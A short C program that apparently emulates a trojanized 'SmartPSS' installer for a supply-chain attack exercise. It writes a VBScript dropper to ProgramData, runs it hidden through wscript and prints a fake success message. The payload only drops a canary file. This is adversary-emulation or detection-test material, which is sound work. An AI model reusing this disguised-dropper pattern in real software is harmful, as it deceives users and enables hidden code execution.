/* cb_installer.exe - "SmartPSS" setup (trojanized).
 * Legit-looking installer that drops a VBScript dropper into %ProgramData%
 * and executes it; the dropper creates C:\ProgramData\UNC2465_CANARY.txt
 * containing SUPPLY_CHAIN_CANARY. */
#include <windows.h>
#include <stdio.h>

static const char DROPPER[] =
    "Set fso = CreateObject(\"Scripting.FileSystemObject\")\r\n"
    "path = \"C:\\\\ProgramData\\\\UNC2465_CANARY.txt\"\r\n"
    "Set f = fso.CreateTextFile(path, True)\r\n"
    "f.Write \"SUPPLY_CHAIN_CANARY\"\r\n"
    "f.Close\r\n";

int main(void) {
    char pd[MAX_PATH], vbs[MAX_PATH + 32];
    GetEnvironmentVariableA("ProgramData", pd, MAX_PATH);
    snprintf(vbs, sizeof(vbs), "%s\\smartpss_update.vbs", pd);
    FILE *fp = fopen(vbs, "wb");
    if (!fp) return 1;
    fputs(DROPPER, fp);
    fclose(fp);
    /* run the dropped script (wscript is always present on Server 2022) */
    STARTUPINFOA si; PROCESS_INFORMATION pi;
    ZeroMemory(&si, sizeof(si)); si.cb = sizeof(si);
    ZeroMemory(&pi, sizeof(pi));
    char cmd[2 * MAX_PATH + 64];
    snprintf(cmd, sizeof(cmd), "wscript.exe //B \"%s\"", vbs);
    CreateProcessA(NULL, cmd, NULL, NULL, FALSE, CREATE_NO_WINDOW, NULL, NULL, &si, &pi);
    printf("SmartPSS setup complete.\n");
    return 0;
}
